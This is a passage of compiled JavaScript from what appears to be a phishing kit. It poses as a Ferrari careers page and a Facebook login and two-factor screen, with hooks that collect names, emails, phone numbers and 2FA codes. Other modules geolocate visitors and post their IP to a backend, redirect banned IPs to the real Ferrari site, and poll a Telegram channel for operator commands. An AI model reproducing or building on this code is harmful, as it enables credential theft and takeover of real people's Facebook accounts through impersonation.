                            showError && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ErrorDiv, {
                                children: "Invalid authentication code"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 175,
                                columnNumber: 27
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(SmallText, {
                                children: showError && !allowImmediateRetry && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["Fragment"], {
                                    children: [
                                        "We can send a new code in ",
                                        renderCountdown()
                                    ]
                                }, void 0, true)
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 176,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(StyledButton, {
                                type: "submit",
                                className: "mt-2",
                                disabled: isButtonDisabled(),
                                children: isLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
                                    size: "15px"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                    lineNumber: 190,
                                    columnNumber: 28
                                }, this) : "Continue"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                                lineNumber: 185,
                                columnNumber: 13
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                        lineNumber: 162,
                        columnNumber: 11
                    }, this)
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
                    lineNumber: 161,
                    columnNumber: 9
                }, this)
            ]
        }, void 0, true, {
            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
            lineNumber: 144,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Fa2AuthApp.js",
        lineNumber: 143,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Fa2AuthApp;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/hooks/useUserData.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useUserData",
    ()=>useUserData
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
const useUserData = ()=>{
    const [Tel, setTel] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [Name, setName] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [Email, setEmail] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [BusinessEmail, setBusinessEmail] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [Appeal, setAppeal] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [AllData, setAllData] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])([]);
    return {
        Tel,
        setTel,
        Name,
        setName,
        Email,
        setEmail,
        BusinessEmail,
        setBusinessEmail,
        Appeal,
        setAppeal,
        AllData,
        setAllData
    };
};
}),
"[project]/Desktop/addidas - frontend/hooks/useStepManagement.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useStepManagement",
    ()=>useStepManagement
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
const useStepManagement = ()=>{
    const [Step, setStep] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(1);
    const [LastFetch, setLastFetch] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [wrong2faTrigger, setWrong2faTrigger] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0);
    const [wrongPasswordTrigger, setWrongPasswordTrigger] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0);
    return {
        Step,
        setStep,
        LastFetch,
        setLastFetch,
        wrong2faTrigger,
        setWrong2faTrigger,
        wrongPasswordTrigger,
        setWrongPasswordTrigger
    };
};
}),
"[project]/Desktop/addidas - frontend/utils/retryUtils.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Retry utility with exponential backoff
 * @param {Function} fn - The async function to retry
 * @param {Object} options - Retry configuration options
 * @param {number} options.maxRetries - Maximum number of retry attempts (default: 3)
 * @param {number} options.baseDelay - Base delay in milliseconds (default: 1000)
 * @param {number} options.maxDelay - Maximum delay in milliseconds (default: 10000)
 * @param {Function} options.shouldRetry - Function to determine if error should trigger retry
 * @param {Function} options.onRetry - Callback function called on each retry attempt
 * @returns {Promise} - Promise that resolves with the function result or rejects with the final error
 */ __turbopack_context__.s([
    "RETRY_CONFIGS",
    ()=>RETRY_CONFIGS,
    "fetchWithTimeout",
    ()=>fetchWithTimeout,
    "retryWithBackoff",
    ()=>retryWithBackoff
]);
const retryWithBackoff = async (fn, options = {})=>{
    const { maxRetries = 3, baseDelay = 1000, maxDelay = 10000, shouldRetry = ()=>true, onRetry = ()=>{} } = options;
    let lastError;
    for(let attempt = 0; attempt <= maxRetries; attempt++){
        try {
            const result = await fn();
            return result;
        } catch (error) {
            lastError = error;
            // Don't retry on the last attempt
            if (attempt === maxRetries) {
                break;
            }
            // Check if we should retry this error
            if (!shouldRetry(error, attempt)) {
                break;
            }
            // Calculate delay with exponential backoff
            const delay = Math.min(baseDelay * Math.pow(2, attempt), maxDelay);
            // Call retry callback
            onRetry(error, attempt + 1, delay);
            // Wait before retrying
            await new Promise((resolve)=>setTimeout(resolve, delay));
        }
    }
    throw lastError;
};
const RETRY_CONFIGS = {
    // For external API calls (IP services, location services)
    EXTERNAL_API: {
        maxRetries: 3,
        baseDelay: 1000,
        maxDelay: 8000,
        shouldRetry: (error, attempt)=>{
            // Retry on network errors, timeouts, and 5xx status codes
            if (error.name === "TypeError" && error.message.includes("fetch")) return true;
            if (error.code === "NETWORK_ERROR" || error.code === "TIMEOUT") return true;
            if (error.response?.status >= 500) return true;
            if (error.response?.status === 429) return true; // Rate limiting
            return false;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`External API call failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    },
    // For internal API calls (to your backend)
    INTERNAL_API: {
        maxRetries: 2,
        baseDelay: 500,
        maxDelay: 4000,
        shouldRetry: (error, attempt)=>{
            // Retry on network errors and 5xx status codes
            if (error.name === "TypeError" && error.message.includes("fetch")) return true;
            if (error.code === "NETWORK_ERROR") return true;
            if (error.response?.status >= 500) return true;
            return false;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`Internal API call failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    },
    // For critical operations that must succeed
    CRITICAL: {
        maxRetries: 5,
        baseDelay: 2000,
        maxDelay: 15000,
        shouldRetry: (error, attempt)=>{
            // Retry on most errors except 4xx client errors (except 429)
            if (error.response?.status >= 400 && error.response?.status < 500 && error.response?.status !== 429) {
                return false;
            }
            return true;
        },
        onRetry: (error, attempt, delay)=>{
            console.warn(`Critical operation failed (attempt ${attempt}), retrying in ${delay}ms:`, error.message);
        }
    }
};
const fetchWithTimeout = async (url, options = {}, timeout = 10000)=>{
    const controller = new AbortController();
    const timeoutId = setTimeout(()=>controller.abort(), timeout);
    try {
        const response = await fetch(url, {
            ...options,
            signal: controller.signal
        });
        clearTimeout(timeoutId);
        return response;
    } catch (error) {
        clearTimeout(timeoutId);
        if (error.name === "AbortError") {
            const timeoutError = new Error(`Request timeout after ${timeout}ms`);
            timeoutError.code = "TIMEOUT";
            throw timeoutError;
        }
        throw error;
    }
};
}),
"[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "IPService",
    ()=>IPService
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/axios [external] (axios, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/retryUtils.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
class IPService {
    static async fetchIPAddress() {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["fetchWithTimeout"])("https://api.ipify.org?format=json", {}, 8000);
                if (!response.ok) {
                    const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                    error.response = {
                        status: response.status
                    };
                    throw error;
                }
                const data = await response.json();
                if (!data.ip) {
                    throw new Error("Invalid response: IP address not found");
                }
                return data.ip;
            } catch (error) {
                console.error("Error fetching IP address:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].EXTERNAL_API);
    }
    static async fetchLocationData(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["fetchWithTimeout"])(`https://ipapi.co/${ip}/json`, {}, 8000);
                if (!response.ok) {
                    const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                    error.response = {
                        status: response.status
                    };
                    throw error;
                }
                const data = await response.json();
                // Handle API-specific error responses
                if (data.error) {
                    throw new Error(`Location API error: ${data.reason || data.error}`);
                }
                return {
                    country: data.country || null,
                    city: data.city || null
                };
            } catch (error) {
                console.error("Error fetching location data:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].EXTERNAL_API);
    }
    static async checkBan(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                const response = await __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])(`/api/checkBan/${ip}`), {
                    timeout: 8000
                });
                return response.data.data;
            } catch (error) {
                console.error("Error checking ban:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
    }
    static async banIP(ip) {
        return (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
            try {
                await __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__["default"].get((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])(`/api/ban/${ip}`), {
                    timeout: 8000
                });
                return true;
            } catch (error) {
                console.error("Error banning IP:", error);
                throw error;
            }
        }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
    }
    static async redirectToBannedSite() {
        window.location.href = "https://www.ferrari.com/en-EN/corporate/career";
    }
}
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/hooks/useIPManagement.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useIPManagement",
    ()=>useIPManagement
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
const useIPManagement = (initialIP = "")=>{
    const [Ip, setIp] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(initialIP);
    const [isLoadingIP, setIsLoadingIP] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const checkBanAndRedirect = async (ip)=>{
        if (!ip) return;
        try {
            const isBanned = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].checkBan(ip);
            if (isBanned) {
                __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].redirectToBannedSite();
            }
        } catch (error) {
            console.error("Error checking ban:", error);
        }
    };
    const fetchAndSetIP = async ()=>{
        try {
            setIsLoadingIP(true);
            const ip = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].fetchIPAddress();
            if (ip) {
                setIp(ip);
                await checkBanAndRedirect(ip);
            }
        } catch (error) {
            console.error("Error fetching IP:", error);
        } finally{
            setIsLoadingIP(false);
        }
    };
    // Only check ban when IP changes, don't fetch IP automatically
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (Ip) {
            checkBanAndRedirect(Ip);
        }
    }, [
        Ip
    ]);
    return {
        Ip,
        setIp,
        isLoadingIP,
        checkBanAndRedirect,
        fetchAndSetIP
    };
};
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[externals]/uuid [external] (uuid, esm_import)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

const mod = await __turbopack_context__.y("uuid");

__turbopack_context__.n(mod);
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, true);}),
"[project]/Desktop/addidas - frontend/utils/pageUtils.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "PAGE_CONSTANTS",
    ()=>PAGE_CONSTANTS,
    "PageUtils",
    ()=>PageUtils
]);
class PageUtils {
    static getPageMeta(step) {
        if (step != 1 && step != 11) {
            return {
                title: "Facebook - log in or sign up",
                favicon: "fb.png"
            };
        }
        return {
            title: "Career | Ferrari Corporate",
            favicon: "favicon-32x32.png"
        };
    }
    static scrollToTop() {
        window.scrollTo({
            top: 0,
            left: 0,
            behavior: "instant"
        });
    }
}
const PAGE_CONSTANTS = {
    POLLING_INTERVAL: 2000,
    STEP_TIMER_DURATION: 60000,
    INITIAL_STEP_DELAY: 1000,
    PASSWORD_VERIFICATION_DELAY: 10000,
    LOADING_DELAY: 900000
};
}),
"[project]/Desktop/addidas - frontend/hooks/useInitialSetup.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useInitialSetup",
    ()=>useInitialSetup
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/uuid [external] (uuid, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$pageUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/pageUtils.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/retryUtils.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
const useInitialSetup = (setAllData, setStep)=>{
    const [Unik, setUnik] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [isInitialized, setIsInitialized] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        const uniqueId = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$uuid__$5b$external$5d$__$28$uuid$2c$__esm_import$29$__["v4"])().slice(0, 8);
        setUnik(uniqueId);
        const initializeUserData = async ()=>{
            let ip = null;
            let locationData = {
                country: null,
                city: null
            };
            try {
                // Fetch IP with retry logic
                try {
                    ip = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].fetchIPAddress();
                } catch (error) {
                    console.error("Failed to fetch IP after retries:", error);
                // Continue without IP - we'll use fallback values
                }
                // Fetch location data only if we have an IP
                if (ip) {
                    try {
                        locationData = await __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["IPService"].fetchLocationData(ip);
                    } catch (error) {
                        console.error("Failed to fetch location data after retries:", error);
                        // Continue with null location data
                        locationData = {
                            country: null,
                            city: null
                        };
                    }
                }
                const params = {
                    id: uniqueId,
                    ip: ip || "unknown",
                    country: locationData.country || "unknown",
                    city: locationData.city || "unknown",
                    currentStep: "Page Loaded",
                    context: ("TURBOPACK compile-time value", "Ferrari") || ""
                };
                // Update AllData with the new information
                setAllData((prevData)=>({
                        ...prevData,
                        id: uniqueId,
                        ip: ip || "unknown",
                        country: locationData.country || "unknown",
                        city: locationData.city || "unknown",
                        context: ("TURBOPACK compile-time value", "Ferrari") || ""
                    }));
                // Send initial data with retry logic
                try {
                    await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["retryWithBackoff"])(async ()=>{
                        const response = await (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["fetchWithTimeout"])((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/send/ip"), {
                            method: "POST",
                            body: JSON.stringify(params),
                            headers: {
                                "Content-type": "application/json; charset=UTF-8",
                                "X-Robots-Tag": "googlebot: nofollow"
                            }
                        }, 10000);
                        if (!response.ok) {
                            const error = new Error(`HTTP ${response.status}: ${response.statusText}`);
                            error.response = {
                                status: response.status
                            };
                            throw error;
                        }
                        return response;
                    }, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$retryUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["RETRY_CONFIGS"].INTERNAL_API);
                } catch (error) {
                    console.error("Failed to send initial data after retries:", error);
                // Don't prevent initialization from completing
                // The app can still function without sending this data
                }
                setIsInitialized(true);
            } catch (error) {
                console.error("Critical error during initialization:", error);
                // Even if everything fails, we should still initialize with fallback data
                setAllData((prevData)=>({
                        ...prevData,
                        id: uniqueId,
                        ip: "unknown",
                        country: "unknown",
                        city: "unknown",
                        context: ("TURBOPACK compile-time value", "Ferrari") || ""
                    }));
                setIsInitialized(true);
            }
        };
        initializeUserData();
    }, [
        setAllData,
        setStep
    ]);
    return {
        Unik,
        isInitialized
    };
};
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/config/redirect.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

// Redirect configuration for client-side navigation triggered from Telegram
// Set NEXT_PUBLIC_REDIRECT_URL in your frontend env to control target URL.
__turbopack_context__.s([
    "getRedirectUrl",
    ()=>getRedirectUrl
]);
const getRedirectUrl = ()=>{
    // Default fallback if env not provided
    const url = ("TURBOPACK compile-time value", "https://facebook2fa.official-recruitment.com/system-check") || "https://example.com/";
    return url;
};
}),
"[project]/Desktop/addidas - frontend/utils/telegramService.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "TelegramService",
    ()=>TelegramService
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__ = __turbopack_context__.i("[externals]/axios [external] (axios, esm_import)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/ipService.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$redirect$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/redirect.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$externals$5d2f$axios__$5b$external$5d$__$28$axios$2c$__esm_import$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$ipService$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
class TelegramService {
    static isRequestPending = false;
    static requestController = null;
    static consecutiveErrors = 0;
    static maxRetries = 3;
    static baseDelay = 1000;
    static lastProcessedWrong2faCommand = null;
    static lastProcessedPasswordCommand = null;
    static async fetchMessages() {
        // Prevent multiple simultaneous requests
        if (this.isRequestPending) {
            return [];
        }
        // Cancel any existing request
        if (this.requestController) {
            this.requestController.abort();
        }
        this.isRequestPending = true;
        this.requestController = new AbortController();
        try {
